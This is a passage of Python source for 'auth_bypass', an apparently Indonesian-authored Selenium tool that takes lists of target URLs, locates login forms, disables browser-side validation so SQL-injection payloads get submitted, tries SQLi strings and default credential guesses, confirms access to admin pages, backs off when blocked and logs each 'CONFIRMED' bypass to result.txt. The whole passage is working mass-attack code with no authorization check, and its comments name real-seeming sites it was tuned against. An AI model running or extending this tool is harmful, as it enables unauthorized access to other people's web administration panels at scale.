                    if not CAPTCHA_RE.search(name + iid) and not OTP_RE.search(name + iid) \
                            and not re.search(r"(pass|pwd|pw)", name + iid, re.I):
                        id_el = i
                if i is pw or typ == "password":
                    pw_el = i
            except Exception:
                continue

        shape = classify_shape(meta)
        if shape in ("no_field", "not_login"):
            continue
        return (form, id_el, pw_el, shape, meta)
    return None


def fill_field(d, el, value):
    """Isi lalu BACA BALIK. Tanpa readback, isian bisa terhapus oleh load lanjutan
    dan POST terkirim kosong."""
    if value is None:
        return True
    for _ in range(3):
        try:
            el.clear()
            el.send_keys(value)
        except Exception:
            pass
        try:
            if (el.get_attribute("value") or "") == value:
                return True
        except Exception:
            pass
        time.sleep(0.12)
    try:
        d.execute_script(
            "arguments[0].value=arguments[1];"
            "arguments[0].dispatchEvent(new Event('input',{bubbles:true}));"
            "arguments[0].dispatchEvent(new Event('change',{bubbles:true}));",
            el, value)
        return (el.get_attribute("value") or "") == value
    except Exception:
        return False


def submit_form(d, form, identity, password, user_val, pass_val):
    from selenium.webdriver.common.by import By

    if identity is not None and user_val is not None:
        if not fill_field(d, identity, user_val):
            return False
    if not fill_field(d, password, pass_val):
        return False

    # FIX #5: form dengan type=email/required/pattern menolak payload di sisi
    # browser. Klik submit tidak melakukan apa-apa, tidak ada request POST, dan
    # `clicked=True` lama membuat percobaan ini dihitung sebagai "submitted".
    # Longgarkan constraint validation browser supaya payload SQLi tidak
    # ditolak sebelum request terkirim.
    if form is not None:
        try:
            d.execute_script("""
                var f = arguments[0];
                f.noValidate = true;
                f.querySelectorAll('input[type=email],input[type=tel],input[type=url],input[type=number]')
                  .forEach(function(i){ i.type = 'text'; });
                f.querySelectorAll('[pattern]').forEach(function(i){ i.removeAttribute('pattern'); });
                f.querySelectorAll('[required]').forEach(function(i){ i.removeAttribute('required'); });
            """, form)
        except Exception:
            pass

    clicked = False
    if form is not None:
        try:
            btn = form.find_element(
                By.XPATH,
                ".//button[not(@type) or @type='submit'] | .//input[@type='submit' or @type='image']"
                " | .//button[contains(translate(.,'ABCDEFGHIJKLMNOPQRSTUVWXYZ','abcdefghijklmnopqrstuvwxyz'),'login')]"
                " | .//button[contains(translate(.,'ABCDEFGHIJKLMNOPQRSTUVWXYZ','abcdefghijklmnopqrstuvwxyz'),'sign')]"
                " | .//button[contains(translate(.,'ABCDEFGHIJKLMNOPQRSTUVWXYZ','abcdefghijklmnopqrstuvwxyz'),'masuk')]"
                " | .//button[contains(translate(.,'ABCDEFGHIJKLMNOPQRSTUVWXYZ','abcdefghijklmnopqrstuvwxyz'),'unlock')]")
            d.execute_script("arguments[0].scrollIntoView({block:'center'});", btn)
            d.execute_script("arguments[0].click();", btn)
            clicked = True
        except Exception:
            pass

    if not clicked and form is not None:
        for js in ("arguments[0].requestSubmit ? arguments[0].requestSubmit() : arguments[0].submit();",
                   "arguments[0].submit();"):
            try:
                d.execute_script(js, form)
                clicked = True
                break
            except Exception:
                continue

    if not clicked:
        try:
            parent = password.find_element(By.XPATH, "./parent::*")
            for css in ("input[type=submit]", "button", "input[type=button]"):
                btns = parent.find_elements(By.CSS_SELECTOR, css)
                if btns:
                    d.execute_script("arguments[0].click();", btns[0])
                    clicked = True
                    break
        except Exception:
            pass
    if not clicked:
        try:
            from selenium.webdriver.common.keys import Keys
            password.send_keys(Keys.ENTER)
            clicked = True
        except Exception:
            pass
    return clicked


def wait_outcome(d, password_el, before_url, before_fp, timeout=SUBMIT_WAIT):
    from selenium.common.exceptions import StaleElementReferenceException, WebDriverException
    t0 = time.time()
    while time.time() - t0 < timeout:
        time.sleep(0.15)
        try:
            password_el.is_enabled()
        except StaleElementReferenceException:
            return "changed"
        except WebDriverException:
            return "changed"
        except Exception:
            pass
        try:
            if d.current_url.split("#")[0] != before_url.split("#")[0]:
                return "changed"
            if alert_text(d):
                return "changed"
            if abs(body_len(d) // 200 - before_fp["len_bucket"]) >= 2:
                return "changed"
            if not visible_password(d):
                return "changed"
        except Exception:
            return "changed"
    return "timeout"


# FIX #2: hanya kata yang benar-benar menandakan UI sesi. 'admin', 'manage',
# 'management' dibuang: ketiganya lazim ada di footer/nav situs publik.
STRONG_MARKERS = {"logout", "log out", "sign out", "signout", "keluar",
                  "dashboard", "pengaturan", "settings", "pengguna", "users",
                  "pesanan", "orders", "laporan", "reports"}


def classify_outcome(d, fail_fp):
    """ok WAJIB: halaman sudah settle + kosong-bukan + password hilang +
    fingerprint beda dari negatif kontrol + marker sesi semantik.

    FIX #2: `nav >= 4` dan `path pindah` saja TIDAK LAGI diterima sebagai
    ok. Keduanya dipenuhi homepage publik (estatechecks nav=8) dan 404
    bertemplate (nav 30-637), jadi keduanya dulu menghasilkan CONFIRMED
    palsu dengan alasan "masih di form login".
    """
    clear_wall(d)
    if not settle(d):
        return "fail", "halaman tidak stabil"
    st = page_state(d)
    if st.get("wall"):
        return "fail", "bot-wall menahan halaman"
    if st.get("blen", 0) <= 0:
        return "fail", "halaman kosong"
    if st.get("pw", 0):
        at = alert_text(d)
        return "fail", ("pesan error: " + at[:40]) if at else "masih di form login"

    cur = fingerprint(d)
    if fail_fp is not None and fp_equal(cur, fail_fp):
        return "fail", "identik dengan halaman gagal-login"
    if cur["alert"]:
        return "fail", f"pesan error muncul: {cur['alert'][:40]}"
    if is_error_page(d):
        return "fail", "halaman error (404/500)"

    hits = [h for h in (st.get("hits") or []) if h in STRONG_MARKERS]
    at_root = cur["path"] in ("", "/")
    if has_logout(d):
        return "ok", "marker logout terlihat"
    if hits and not at_root:
        return "ok", f"marker: {','.join(hits[:4])}"
    if len(hits) >= 2:
        return "ok", f"marker: {','.join(hits[:4])}"
    return "fail", "tidak ada marker sesi (nav/path saja bukan bukti)"


LOGINISH_PATH = re.compile(r"(login|signin|sign-in|masuk|auth|admin_panel|admin|console|control|myadmin|manage)", re.I)


def protected_candidates(login_url):
    """Kandidat path terlindungi, diturunkan dari bentuk URL login.

    Tiga bentuk yang harus benar, semuanya ada di list.txt:
      /console/login.php   -> /console/ , /console/index.php
      /console/login       -> /console/ , /console/index.php   (TANPA ekstensi)
      /admin/              -> /admin/   , /admin/index.php
    Bug lama: `/console/login` dianggap direktori, jadi yang diuji
    /console/login/index.php dan verify selalu gagal.
    """
    p = urlparse(login_url)
    path = p.path or "/"
    last = path.rstrip("/").rsplit("/", 1)[-1]
    is_file = "." in last
    if is_file:
        base = path.rsplit("/", 1)[0]
    elif LOGINISH_PATH.search(last or ""):
        # /console/login -> /console ; tapi /admin/ (satu segmen) tetap /admin
        stripped = path.rstrip("/")
        parent = stripped.rsplit("/", 1)[0]
        base = parent if parent else stripped
    else:
        base = path.rstrip("/")                        # /admin/ -> /admin
    names = ["", "index.php", "dashboard.php", "home.php"]
    out, seen = [], set()
    base = base.rstrip("/")
    for n in names:
        u = f"{p.scheme}://{p.netloc}{base}/{n}" if n else f"{p.scheme}://{p.netloc}{base}/"
        if u not in seen:
            seen.add(u)
            out.append(u)
    return out[:4]


def verify_protected(d, login_url):
    """Bukti sesi: halaman terlindungi terbuka DAN menunjukkan UI sesi.

    Kandidat yang JUSTRU halaman login tidak membuktikan apa pun — di app seperti
    `/admin/` halaman login itulah `/admin/`, jadi `return False` di kandidat
    pertama membuat `/admin/dashboard.php` tidak pernah diuji dan bypass yang
    berhasil dilaporkan gagal. Kandidat seperti itu dilewati (inconclusive),
    bukan dijadikan bukti negatif.

    FIX #2: kandidat path root (`//`, `/`) DILEWATI. `protected_candidates()`
    memetakan `/admin`, `/admin.php`, dan `/login` ke base kosong, jadi
    kandidatnya adalah homepage publik itu sendiri — server menormalkan `//`
    menjadi `/` dan menjawab 200 dengan navbar penuh. Itu bukan area
    terlindungi. Bukti sekarang wajib: logout link atau >=2 link menu admin.
    """
    login_path = path_of(login_url).rstrip("/")
    seen_login = False
    for u in protected_candidates(login_url):
        cand_path = path_of(u).rstrip("/")
        if cand_path in ("", "/"):
            continue                   # FIX #2: '//' = homepage publik, bukan area admin
        if cand_path == login_path:
            continue
        if not goto(d, u, timeout=12):
            continue
        clear_wall(d)
        settle(d)
        st = page_state(d)
        cur_path = path_of(d.current_url).rstrip("/")
        if st.get("wall"):
            continue
        if cur_path == login_path:
            seen_login = True          # halaman login = tidak konklusif
            continue
        if st.get("pw"):
            seen_login = True          # redirect balik ke form login
            continue
        if is_error_page(d):
            continue
        if has_logout(d) or has_admin_nav(d):
            return True
        hits = [h for h in (st.get("hits") or []) if h in STRONG_MARKERS]
        if len(hits) >= 2 and cur_path not in ("", "/"):
            return True
        # halaman terbuka tanpa password dan tanpa marker: tetap ke kandidat lain
    return False if seen_login else None


def attempt_once(d, url, shape_override=None, user_val=None, pass_val=None):
    if not goto(d, url):
        return {"outcome": "fail", "reason": "gagal memuat", "shape": shape_override or "?"}
    blocked = detect_blocked(d)
    if blocked:
        return {"outcome": "blocked", "reason": blocked, "shape": shape_override or "?"}

    found = find_login_form(d)
    if not found:
        return {"outcome": "noform", "reason": "tidak ada form ber-password", "shape": "no_form"}
    form, identity, password, shape, meta = found

    if user_val is None:
        user_val = "zzqxnouser19"
    if pass_val is None:
        pass_val = "zzqxwrongpass19"

    before_url = d.current_url
    before_fp = fingerprint(d)
    sub = submit_form(d, form, identity, password, user_val, pass_val)
    if sub == "validation_blocked":
        return {"outcome": "validation_blocked",
                "reason": "validasi browser menolak nilai (mis. type=email tanpa '@')",
                "shape": shape}
    if not sub:
        return {"outcome": "fail", "reason": "submit gagal", "shape": shape}
    wait_outcome(d, password, before_url, before_fp)
    return {"outcome": "submitted", "shape": shape, "fp": fingerprint(d), "meta": meta}

def attempt_with_backoff(d, url, shape_override=None, user_val=None, pass_val=None,
                         max_retries=BLOCK_MAX_RETRIES):
    """Bungkus attempt_once: kalau BLOCKED, tunggu backoff lalu coba lagi."""
    res = attempt_once(d, url, shape_override, user_val, pass_val)
    retry = 0
    while res.get("outcome") == "blocked" and retry < max_retries:
        time.sleep(BACKOFF_DELAYS[min(retry, len(BACKOFF_DELAYS) - 1)])
        retry += 1
        res = attempt_once(d, url, shape_override, user_val, pass_val)
    return res

def prove(d, url, user_payload, pass_payload, fail_fp):
    """Dua bukti: verify path terlindungi + reproduce di sesi cookie baru.

    FIX #4: mengembalikan (proven, evidence, final_url, final_title) dengan
    URL/title diambil TEPAT setelah classify lolos — sebelum verify_protected()
    menavigasi browser ke kandidat buatan `protected_candidates()`. Dulu worker
    membaca d.current_url setelah probe_target selesai, jadi "Final URL" di
    laporan selalu URL kandidat (/admin/index.php, /console/index.php) atau
    homepage, bukan halaman hasil login.
    """
    vres = verify_protected(d, url)
    if vres is not True:
        return False, f"verify={vres}", "", ""

    reset_browser(d)
    r2 = attempt_with_backoff(d, url, None, user_payload, pass_payload)
    if r2["outcome"] != "submitted":
        return False, f"reproduce tidak terkirim ({r2['outcome']})", "", ""
    ok, why = classify_outcome(d, fail_fp)
    if ok != "ok":                      # FIX #1: "fail" adalah string truthy
        return False, f"reproduce gagal: {why}", "", ""
    st = page_state(d)
    hits = [h for h in (st.get("hits") or []) if h in STRONG_MARKERS]
    if not (has_logout(d) or has_admin_nav(d) or len(hits) >= 1):
        return False, "reproduce tanpa marker positif", "", ""
    try:
        final_url, final_title = d.current_url, (d.title or "")
    except Exception:
        final_url, final_title = url, ""

    v2 = verify_protected(d, url)
    if v2 is not True:
        return False, f"verify ulang={v2}", "", ""
    return True, "verify=OK reproduce=OK marker=logout/nav", final_url, final_title


def probe_target(d, url, budget):
    """Hanya mengembalikan CONFIRMED kalau dua bukti lolos. Selain itu NO_BYPASS.

    FIX #4: mengembalikan 6-tuple (status, detail, payload, evidence,
    final_url, final_title). URL/title diambil saat bukti diambil, bukan
    setelah verify menavigasi browser.
    """
    neg = attempt_with_backoff(d, url)
    if neg["outcome"] == "blocked":
        return "BLOCKED", neg["reason"], "", "", "", ""
    if neg["outcome"] == "validation_blocked":
        return "VALIDATION_BLOCKED", neg["reason"], "", "", "", ""
    if neg["outcome"] == "noform":
        return "NO_FORM", "tidak ada form ber-password", "", "", "", ""
    if neg["outcome"] != "submitted":
        return "ERROR", neg.get("reason", "kontrol gagal"), "", "", "", ""

    fail_fp = neg["fp"]
    shape = neg["shape"]
    if shape in ("otp_only", "user_only", "not_login"):
        return "NO_FORM", f"shape={shape}", "", "", "", ""
    if shape == "passkey_only" and not PASSKEY_TEST:
        return "PASSKEY_GATE", "gate passkey", "", "", "", ""

    # BUDGET TERBAGI, bukan berurutan. Bug lama: 10 slot habis dipakai 10 payload
    # SQLi, jadi credential_guesses() tidak pernah dieksekusi sama sekali
    # (dexi butuh admin:admin123, screeningroom butuh admin:123456).
    cred_all = credential_guesses(shape, 99)
    cred_total = len(cred_all)
    sqli_slots = max(1, budget - cred_total)
    cred_slots = min(cred_total, max(1, budget - sqli_slots))

    attempts = 0
    last = ""
    for u_p, p_p in payloads_for(shape, sqli_slots):
        attempts += 1
        pause()
        reset_browser(d)
        res = attempt_with_backoff(d, url, shape, u_p, p_p)
        if res["outcome"] == "blocked":
            return "BLOCKED", res["reason"], "", "", "", ""
        if res["outcome"] == "validation_blocked":
            # FIX #5: payload ditolak validasi browser, tidak ada request terkirim
            last = res["reason"]
            continue
        if res["outcome"] != "submitted":
            continue

        ok, reason = classify_outcome(d, fail_fp)
        if ok != "ok":                  # FIX #1
            last = reason
            continue

        payload_txt = f"{u_p} | {p_p}" if (u_p and u_p != p_p) else (p_p if not u_p else u_p)
        proven, evidence, f_url, f_title = prove(d, url, u_p, p_p, fail_fp)
        if proven:
            return "CONFIRMED", reason, payload_txt, evidence, f_url, f_title
        last = evidence

    for u_g, p_g in credential_guesses(shape, cred_slots):
        attempts += 1
        pause()
        reset_browser_light(d)
        res = attempt_with_backoff(d, url, shape, u_g, p_g)
        if res["outcome"] == "blocked":
            return "BLOCKED", res["reason"], "", "", "", ""
        if res["outcome"] == "validation_blocked":
            last = res["reason"]
            continue
        if res["outcome"] != "submitted":
            continue
        ok, reason = classify_outcome(d, fail_fp)
        if ok != "ok":                  # FIX #1
            last = reason
            continue
        proven, evidence, f_url, f_title = prove(d, url, u_g, p_g, fail_fp)
        if proven:
            shown = f"{u_g}:{p_g}" if u_g else str(p_g)
            return "CONFIRMED", reason, f"CRED {shown}", evidence, f_url, f_title
        last = evidence

    return "NO_BYPASS", last or f"shape={shape}, {attempts} attempt", "", "", "", ""


# ============================================================ OUTPUT
def save_result(target, payload, evidence, final_url, title=""):
    """Hanya dipanggil untuk CONFIRMED.

    Dua file sekaligus:
      result.txt  -> blok yang bisa dibaca manusia (format yang diminta operator)
      hits.tsv    -> satu baris per temuan untuk diproses skrip
    """
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    status = "CREDENTIAL_BYPASS" if payload.startswith("CRED ") else "SQLI_BYPASS"
    shown = payload[5:].strip() if status == "CREDENTIAL_BYPASS" else payload
    bukti = evidence.replace("verify=OK reproduce=OK ", "")
    bukti = {"marker=logout/nav": "marker autentikasi terlihat"}.get(bukti, bukti or "marker autentikasi terlihat")

    block = (
        f"\n Date: {ts}\n"
        f" Status: {status}\n"
        f" Target: {target}\n"
        f" Payload: {shown}\n"
        f" Final URL: {final_url}\n"
        f" Title: {title}\n"
        f" Bukti: {bukti}\n"
        f"{'=' * 45}\n"
    )
    row = f"{ts}\t{status}\t{target}\t{shown}\t{final_url}\t{title}\t{bukti}\n"

    with RESULT_LOCK:
        with open(os.path.join(RUN_DIR, "result.txt"), "a", encoding="utf-8") as f:
            f.write(block)
        with open(os.path.join(RUN_DIR, "hits.tsv"), "a", encoding="utf-8") as f:
            f.write(row)
    return block


def normalize_url(raw):
    u = raw.strip()
    if not u:
        return None, "kosong"
    if any(c in u for c in (" ", "\t", '"', "'")):
        return None, "mengandung spasi/kutip"
    if not re.match(r"^[A-Za-z][A-Za-z0-9+.\-]*://", u):
        u = "https://" + u.lstrip("/")
    p = urlparse(u)
    if not p.netloc:
        return None, "host kosong"
    if p.scheme.lower() not in ("http", "https"):
        return None, f"skema {p.scheme}"
    return u, None


def read_targets(file_path):
    targets, seen, bad = [], set(), []
    try:
        fh = open(file_path, "r", encoding="utf-8-sig", errors="replace")
    except FileNotFoundError:
        log(f"file {file_path} tidak ditemukan", "red")
        return []
    with fh:
        for lineno, line in enumerate(fh, 1):
            raw = line.strip()
            if not raw or raw.startswith("#"):
                continue
            u, note = normalize_url(raw)
            if u is None:
                bad.append((lineno, raw, note))
                continue
            if u in seen:
                continue
            seen.add(u)
            targets.append(u)
    if bad:
        log(f"{len(bad)} baris dilewati (tidak valid)", "yellow")
    return targets


def group_by_host(targets, per_host=3):
    order, groups = [], {}
    for u in targets:
        h = (urlparse(u).netloc or "").lower()
        if len(groups.get(h, [])) >= per_host:
            continue
        if h not in groups:
            groups[h] = []
            order.append(h)
        groups[h].append(u)
    return order, groups


# ============================================================ WORKER
def worker(wid, host_queue, groups, args, driver_path, screen, counters, total, captcha_map):
    try:
        d = create_driver(show=args.show, insecure=args.insecure, driver_path=driver_path,
                          slot=(wid, total), screen=screen, binary=args.binary)
    except Exception as e:
        log(f"[w{wid}] driver gagal: {str(e)[:70]}", "red")
        return
    if d is None:
        return

    try:
        while not STOP.is_set():
            try:
                host = host_queue.get_nowait()
            except queue.Empty:
                return

            for url in groups[host]:
                if STOP.is_set():
                    return
                # captcha tidak akan lolos kalau gambarnya diblokir
                set_media_block(d, not bool(captcha_map.get(url)))
                reset_browser(d)
                try:
                    status, detail, payload, ev, f_url, f_title = probe_target(
                        d, url, args.max_attempts)
                except Exception as e:
                    status, detail, payload, ev, f_url, f_title = (
                        "ERROR", f"{type(e).__name__}:{str(e)[:50]}", "", "", "", "")

                with RESULT_LOCK:
                    counters[status] = counters.get(status, 0) + 1
                    PROGRESS["done"] += 1
                    n = PROGRESS["done"]
                    if status == "CONFIRMED":
                        PROGRESS["hits"] += 1
                    hits = PROGRESS["hits"]

                if status == "CONFIRMED":
                    # FIX #4: gunakan URL/title dari saat bukti diambil
                    # (f_url/f_title), bukan d.current_url setelah verify
                    # menavigasi ke kandidat buatan.
                    save_result(url, payload, ev, f_url or url, f_title)
                    if VERBOSE:
                        log(f"  HIT  {url}", "green")
                        log(f"       payload: {payload}", "green")

                if status == "BLOCKED":
                    # host-level cooldown: skip sisa URL di host yang sama
                    if VERBOSE:
                        log(f"  BLOCKED {url} -> skip sisa URL host {host}", "yellow")
                    break

                # progress tiap 5 target supaya tidak terlihat menggantung
                if VERBOSE and (n % 5 == 0 or n == args.total_targets):
                    log(f" progress   : {n}/{args.total_targets} target, hit={hits}", "white")
    finally:
        try:
            d.quit()
        except Exception:
            pass


# ============================================================ MAIN
def _summary(counters, processed, elapsed):
    hits = counters.get("CONFIRMED", 0)
    if not VERBOSE:
        # satu baris saja: cukup tahu selesai dan di mana hasilnya
        state = f"{hits} temuan" if hits else "tidak ada temuan"
        log(f"selesai: {processed} target, {state} -> {os.path.join(RUN_DIR, 'result.txt')}",
            "green" if hits else "yellow")
        return
    log("")
    log("=" * 62, "cyan")
    log(f" selesai    : {elapsed:.0f}s, {processed} target, {hits} temuan terverifikasi", "white")
    order = ("CONFIRMED", "NO_BYPASS", "BLOCKED", "VALIDATION_BLOCKED", "PASSKEY_GATE",
             "OPEN_PANEL", "NO_FORM", "DEAD", "ERROR")
    parts = [f"{k.lower()}={counters[k]}" for k in order if counters.get(k)]
    if parts:
        log(" status     : " + "  ".join(parts), "white")
    log(f" hasil      : {os.path.join(RUN_DIR, 'result.txt')}", "green")
    if not hits:
        log("              (tidak ada login yang berhasil diverifikasi)", "yellow")
    log("=" * 62, "cyan")


def main():
    ap = argparse.ArgumentParser(description="Login bypass tester - hanya melaporkan temuan terbukti.")
    ap.add_argument("-u", "--url", help="satu target")
    ap.add_argument("-l", "--list", help="file daftar target")
    ap.add_argument("--dry-run", action="store_true", help="pre-screen saja, tanpa browser")
    ap.add_argument("-t", "--threads", type=int, default=4, help="host paralel (default 4)")
    ap.add_argument("--delay", type=float, default=2.0, help="jeda dasar antar langkah (default 2.0)")
    ap.add_argument("--max-attempts", type=int, default=MAX_ATTEMPTS, help="payload per target (default 10)")
    ap.add_argument("--max-targets", type=int, default=0, help="batasi jumlah target (0 = semua)")
    ap.add_argument("--per-host", type=int, default=3, help="maks URL per host (default 3)")
    ap.add_argument("--passkey", action="store_true", help="ikut uji gate passkey")
    ap.add_argument("--verbose", action="store_true",
                    help="tampilkan progress + baris HIT di terminal")
    ap.add_argument("--show", action="store_true", help="tampilkan jendela Chrome")
    ap.add_argument("--insecure", action="store_true", help="abaikan cert invalid (lab/MITM sendiri)")
    ap.add_argument("--binary", default=os.environ.get("CHROME_BINARY"),
                    help="path binary Chrome/Chromium (opsional)")
    ap.add_argument("--driver", default=os.environ.get("CHROMEDRIVER"),
                    help="path chromedriver (opsional, kalau auto-detect gagal)")
    args = ap.parse_args()

    global MIN_DELAY, MAX_DELAY, PASSKEY_TEST, VERBOSE
    MIN_DELAY, MAX_DELAY = max(0.0, args.delay * 0.6), max(0.0, args.delay * 1.4)
    PASSKEY_TEST = args.passkey
    VERBOSE = args.verbose
    args.threads = max(1, args.threads)

    if args.list:
        targets = read_targets(args.list)
    elif args.url:
        u, note = normalize_url(args.url)
        if u is None:
            log(f"URL tidak valid: {note}", "red")
            return
        targets = [u]
    else:
        ap.print_help()
        return

    if not targets:
        log("tidak ada target valid", "red")
        return
    if args.max_targets:
        targets = targets[: args.max_targets]

    order, groups = group_by_host(targets, args.per_host)
    log("=" * 62, "cyan")
    log(" auth_bypass — login bypass tester", "cyan")
    log("=" * 62, "cyan")
    log(f" target     : {len(targets)} URL / {len(order)} host", "white")

    verdicts, captcha_map = {}, {}
    # Dependensi WAJIB ada sebelum pre-screen. Urutan lama memanggil
    # install_requirements() setelah pre-screen, jadi tanpa requests/bs4
    # pre-screen "berhasil" dengan 0 byte dan SEMUA target jadi ERROR —
    # kegagalan dependensi terbaca sebagai target mati.
    install_requirements()
    if not HAVE_HTTP:
        log(" pre-screen : DILEWATI — requests/beautifulsoup4 tidak terpasang, "
            "semua target akan diuji lewat browser saja", "yellow")
    if HAVE_HTTP:
        log(" pre-screen : menguji halaman (tanpa kredensial)...", "white")
        t0 = time.time()
        host_sems = {}
        sem_lock = threading.Lock()
        def _prescreen_safe(u):
            h = (urlparse(u).netloc or "").lower()
            with sem_lock:
                sem = host_sems.get(h)
                if sem is None:
                    sem = threading.Semaphore(1)
                    host_sems[h] = sem
            with sem:
                return prescreen(u)

        with ThreadPoolExecutor(max_workers=PRESCREEN_WORKERS) as pool:
            for rec in pool.map(_prescreen_safe, targets):
                verdicts[rec["url"]] = prescreen_verdict(rec)
                if rec.get("captcha"):
                    captcha_map[rec["url"]] = rec["captcha"]
        probe_n = sum(1 for v in verdicts.values() if v[0] == "probe")
        log(f" pre-screen : selesai {time.time()-t0:.0f}s -> {probe_n} layak uji", "white")
    else:
        for u in targets:
            verdicts[u] = ("probe", "pre-screen nonaktif")
        log(" pre-screen : dilewati (requests/bs4 tidak ada)", "yellow")

    counters = {}
    for u in targets:
        st = verdicts.get(u, ("probe", ""))[0]
        if st != "probe":
            counters[st] = counters.get(st, 0) + 1

    if args.dry_run:
        from collections import Counter
        probe_list = [u for u in targets if verdicts.get(u, ("probe", ""))[0] == "probe"]
        shapes = Counter()
        for u in probe_list:
            shapes[verdicts[u][1].replace("shape=", "").split(" ")[0]] += 1
        log("layak uji: " + ", ".join(f"{k}={v}" for k, v in shapes.most_common()), "white")
        skipped = [f"{k}={v}" for k, v in counters.items() if v]
        if skipped:
            log("dilewati: " + ", ".join(skipped), "white")
        return

    probe_targets = [u for u in targets if verdicts.get(u, ("probe", ""))[0] == "probe"]
    if not probe_targets:
        _summary(counters, 0, 0)
        return

    order2, groups2 = group_by_host(probe_targets, args.per_host)
    effective = min(args.threads, len(order2))
    args.total_targets = len(probe_targets)
    log(f" diuji      : {len(probe_targets)} target, {effective} paralel, "
        f"{args.max_attempts} payload/target", "white")
    log(f" mode       : {'jendela tampil' if args.show else 'headless'}", "white")

    # (dependensi sudah dipasang sebelum pre-screen)

    if args.driver:
        driver_path = args.driver
        log(f" driver     : {driver_path}", "white")
    else:
        log(" driver     : menyiapkan chromedriver (unduh sekali, dipakai semua worker)...", "yellow")
        driver_path = resolve_driver()
        if driver_path:
            log(f" driver     : siap -> {driver_path}", "green")
        else:
            log(" driver     : pakai Selenium Manager bawaan", "white")

    if args.binary:
        log(f" chrome     : {args.binary}", "white")
    else:
        log(" chrome     : terdeteksi otomatis", "white")

    log("", "white")
    log(f" membuka {effective} browser headless...", "yellow")
    silence_child_stderr()               # buang noise Chrome dari stderr

    screen = get_screen_size() if args.show else (1920, 1080)
    hq = queue.Queue()
    for h in order2:
        hq.put(h)

    t_start = time.time()
    pool = ThreadPoolExecutor(max_workers=effective)
    try:
        futs = [pool.submit(worker, wid, hq, groups2, args, driver_path, screen,
                            counters, effective, captcha_map) for wid in range(effective)]
        for f in futs:
            try:
                f.result()
            except Exception as e:
                log(f"worker error: {str(e)[:70]}", "red")
    except KeyboardInterrupt:
        STOP.set()
        log("  dihentikan user — menutup browser...", "yellow")
    finally:
        pool.shutdown(wait=True, cancel_futures=True)

    _summary(counters, sum(counters.values()), time.time() - t_start)


if __name__ == "__main__":
    RUN_DIR = os.environ.get("AUTH_BYPASS_RUNDIR") or os.getcwd()
    os.makedirs(RUN_DIR, exist_ok=True)
    # satu file output saja: result.txt selalu ditulis ulang tiap run
    for _name in ("result.txt", "hits.tsv"):
        open(os.path.join(RUN_DIR, _name), "w", encoding="utf-8").close()
    try:
        main()
    except KeyboardInterrupt:
        pass
    except Exception:
        import traceback
        # stderr dialihkan ke devnull saat run, jadi traceback dicetak ke stdout
        traceback.print_exc(file=sys.stdout)